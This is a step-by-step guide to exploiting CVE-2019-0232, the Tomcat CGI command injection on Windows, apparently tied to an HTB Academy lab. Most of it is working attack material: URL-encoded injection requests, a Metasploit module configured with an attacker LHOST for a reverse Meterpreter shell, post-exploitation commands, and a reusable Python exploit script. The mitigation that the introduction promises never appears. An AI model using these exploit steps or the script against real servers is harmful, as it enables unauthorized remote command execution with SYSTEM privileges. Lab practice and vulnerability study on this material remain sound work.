## Advanced Tomcat Exploitation Guide

### Overview of CVE-2019-0232 (Tomcat CGI Command Injection)

CVE-2019-0232 is a critical vulnerability in Apache Tomcat that allows an attacker to execute arbitrary commands on the server with SYSTEM privileges. This guide provides detailed steps for discovering, exploiting, and mitigating this vulnerability.

### Discovery Phase

#### Port Scanning
Use `nmap` to identify open ports and services running on the target machine.
```bash
nmap -p- -sC -Pn TARGET_IP --open
```

#### Service Enumeration
Identify specific Tomcat services using HTTP headers and directory listings.
```bash
curl http://TARGET_IP:8080/
curl http://TARGET_IP:8080/manager/status
curl http://TARGET_IP:8080/host-manager/html/listAllHosts.jsp
```

#### CGI Script Discovery
Fuzz for CGI scripts using `ffuf` or similar tools.
```bash
ffuf -w /usr/share/seclists/Fuzzing/urls.txt -u http://TARGET_IP:8080/cgi/FUZZ.bat
```

### Exploitation Phase

#### Manual Command Injection
Inject commands via the CGI script URL to execute arbitrary commands.
```bash
curl "http://TARGET_IP:8080/cgi/cmd.bat?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe"
```

#### Metasploit Exploitation

1. **Load the exploit module**
   ```bash
   msfconsole -q
   use exploit/windows/http/tomcat_cgi_cmdlineargs
   ```

2. **Set options**
   ```bash
   set RHOSTS TARGET_IP
   set TARGETURI /cgi/cmd.bat
   set LHOST attacker_ip
   set FORCEEXPLOIT true
   ```

3. **Run the exploit**
   ```bash
   run
   ```

### Post-Exploitation

#### Meterpreter Session Management
Verify successful shell establishment and gather system information.
```bash
sysinfo
getuid
ps
```

#### Flag Retrieval
Access the flag file on the Administrator desktop.
```bash
cat C:/Users/Administrator/Desktop/flag.txt
```

### Alternative Exploitation Methods

#### Python Script for Command Injection
A simple Python script to automate command injection.
```python
import requests
import urllib.parse

def exploit_cve_2019_0232(target_url, command):
    encoded_cmd = urllib.parse.quote(command, safe='')
    exploit_url = f"{target_url}?&{encoded_cmd}"
    
    try:
        response = requests.get(exploit_url)
        
        if response.status_code == 200:
            print(f"[+] Command executed successfully:")
            print(response.text)
        else:
            print(f"[-] Exploit failed with status: {response.status_code}")
            
    except Exception as e:
        print(f"[-] Request failed: {e}")

# Usage example
target_url = "http://TARGET_IP:8080/cgi/cmd.bat"
command = "c:\\windows\\system32\\whoami.exe"
exploit_cve_2019_0232(target_url, command)
```

### Technical Analysis

#### Vulnerability Root Cause
- **JRE Argument Parsing Flaw**: The JRE on Windows misinterprets certain URL-encoded arguments as command-line parameters.
- **CGI Servlet Configuration**: CGI servlets configured with `enableCmdLineArguments=true` are vulnerable to command injection.

#### Exploitation Requirements
- **Windows Operating System**
- **Tomcat Version 9.0.0.M1 to 9.0.17 (or equivalent 8.5.x/7.0.x)**
- **CGI Servlet Enabled with `enableCmdLineArguments=true`**

### HTB Academy Lab: CGI Command Injection

#### Step-by-Step Guide
1. **Service Discovery**: Use `nmap` to identify Tomcat services.
2. **CGI Script Discovery**: Fuzz for `.bat` files in the `/cgi/` directory.
3. **Command Injection**: Execute commands via URL-encoded parameters.

### Next Steps

After mastering Tomcat exploitation:
- Explore Jenkins discovery and attacks
- Learn about Java deserialization vulnerabilities
- Assess Spring Boot security

**Key Takeaway:** Understanding and exploiting Tomcat vulnerabilities is crucial for advanced penetration testing, providing immediate access to critical systems with high privileges.